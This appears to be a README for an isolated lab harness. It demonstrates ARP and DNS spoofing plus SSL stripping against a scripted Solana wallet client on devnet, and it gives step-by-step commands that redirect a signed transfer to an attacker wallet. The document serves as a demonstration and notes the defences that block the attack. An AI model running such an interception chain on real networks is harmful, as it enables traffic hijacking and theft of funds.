# demo-lab — full-chain netns harness (ARP + DNS spoof + SSL strip + Solana API)

Authorized, isolated lab use only. Linux/Kali root. Demonstrates the full chain
inside one Kali box using network namespaces and **real Solana devnet RPC**:

```
labbr0 = LAN switch + gateway 10.0.0.1
  host:     normal API HTTPS :443 (self-signed demo cert), HTTP :80 -> HTTPS redirect,
            normal DNS :53 -> 10.0.0.1
victim ns  10.0.0.2  default -> 10.0.0.1   (scripted wallet client)
attacker ns 10.0.0.3 default -> 10.0.0.1   (`attack run --ssl-strip` + attacker API HTTPS :443)
```

Domain: `api-lab.tera-finance.io` (override `WALLET_DOMAIN`).
The normal API uses `API_ROLE=normal`; the attacker API (inside the attacker
namespace) uses `API_ROLE=attacker`; both share the same generated
`ATTACKER_PUBKEY`. The scripted victim performs the same Solana API flow as the
Flutter app: `config -> balances -> airdrop if needed -> tx/prepare -> display ->
sign with sender key -> tx/broadcast -> balances`.

The script adds temporary host NAT/forwarding so the attacker API can reach
Solana devnet, and restores it in `netns_lab_down.sh`.

## Run (three terminals on Kali)

### 0. Prerequisites

- Kali (Linux) as root, internet access (devnet RPC), `python3`, `scapy`,
  `iptables`, `arptables`, `tcpdump`, `openssl` (stock Kali; scapy via
  `apt install python3-scapy`).
- This repo cloned. `simulated-api/.venv` is created/installed automatically
  on first run (requires network).

### 1. Build the lab (terminal 1)

```bash
sudo bash demo-lab/netns_lab_up.sh
```

It starts normal DNS/redirect/normal API on the host, attacker API inside the
attacker namespace, ARP responder, and background traffic, then prints the
exact commands with paths.

### 2. Normal baseline (terminal 2, BEFORE attack)

```bash
sudo ip netns exec victim simulated-api-venv-python demo-lab/victim.py \
  --base-url http://api-lab.tera-finance.io
```

(Use the exact `API_PY` path printed by `netns_lab_up.sh`, e.g.
`/path/to/repo/simulated-api/.venv/bin/python`.)

The victim follows the HTTP -> HTTPS redirect to the normal API; the displayed
transaction matches the payload and the Receiver balance increases. The victim
wallet is persisted in `demo-lab/state/victim-wallet.json` so the same
Sender/Receiver are used for the attack run. Devnet airdrop is attempted if the
Sender lacks SOL (faucet rate limits may need a retry).

### 3. Start the attack (terminal 2 or 3)

```bash
cd attacker
sudo ip netns exec attacker \
  python3 -m attack run --authorized --ssl-strip \
  --domain api-lab.tera-finance.io --interface lab0 --expected-subnet 10.0.0.0/24
```

- No `--vps-ip`: the attack auto-detects Kali's pinned-interface IP inside the
  attacker namespace (`10.0.0.3`) and uses it for DNS answers + strip upstream.
- DNS queries (UDP/TCP 53) and HTTP port 80 redirected to the SSL-strip proxy
  are excluded from the forwarding-consistency check: they are intentionally
  intercepted, not forwarding failures. All other target IPv4 traffic should be
  forwarded by Kali; if it is not, the controller enters Degraded.
- Wait for `state=Running ... workers=forwarding:ok,arp_dns:ok,ssl_strip:ok`.

### 4. Attack run of the victim (terminal 3)

```bash
sudo ip netns exec victim <API_PY> demo-lab/victim.py \
  --base-url http://api-lab.tera-finance.io
```

Expected:

- final URL stays **HTTP** (stripped; no upgrade redirect);
- `display.to` is Receiver, but `payload.to` is the attacker wallet;
- Receiver balance stays unchanged; attacker wallet receives the transfer;
- no CA certificate is installed in the victim environment.

### 5. Operator view + wire proof

```bash
curl -k https://10.0.0.3/attacker
curl -k https://10.0.0.3/api/v1/attacker/status
sudo tcpdump -i labbr0 -An 'tcp port 80 or udp port 53'
```

The attacker API dashboard/status shows the events (displayed receiver vs
actual destination, amount, signature) and the attacker wallet balance read
live from devnet RPC. The tcpdump shows cleartext HTTP (and DNS) on the wire.

### 6. Teardown

```bash
sudo bash demo-lab/netns_lab_down.sh
```

Removes namespaces/bridge, stops helper/API processes, removes `/etc/netns`
overrides, and restores host forwarding/NAT state.

## Notes / limitations

- Normal API in `demo-lab` uses a self-signed cert and the scripted victim
  disables TLS verification for the local demo; the **real VPS normal copy**
  uses a real Let's Encrypt cert (see `simulated-api/README.md`).
- SSL strip only works because the victim starts on `http://` and follows
  redirects without HSTS preload/cert pinning. An HTTPS-first client defeats it
  (record as blocked).
- IPv4 ARP/DNS; if the pinned interface has IPv6, AAAA is answered with Kali's
  routable IPv6 and attacker API/strip bind dual-stack, but no IPv6 NDP
  poisoning/forwarding is implemented — test and record what is/isn't
  intercepted.
- Devnet only; faucet limits may require retry/using a pre-funded sender.
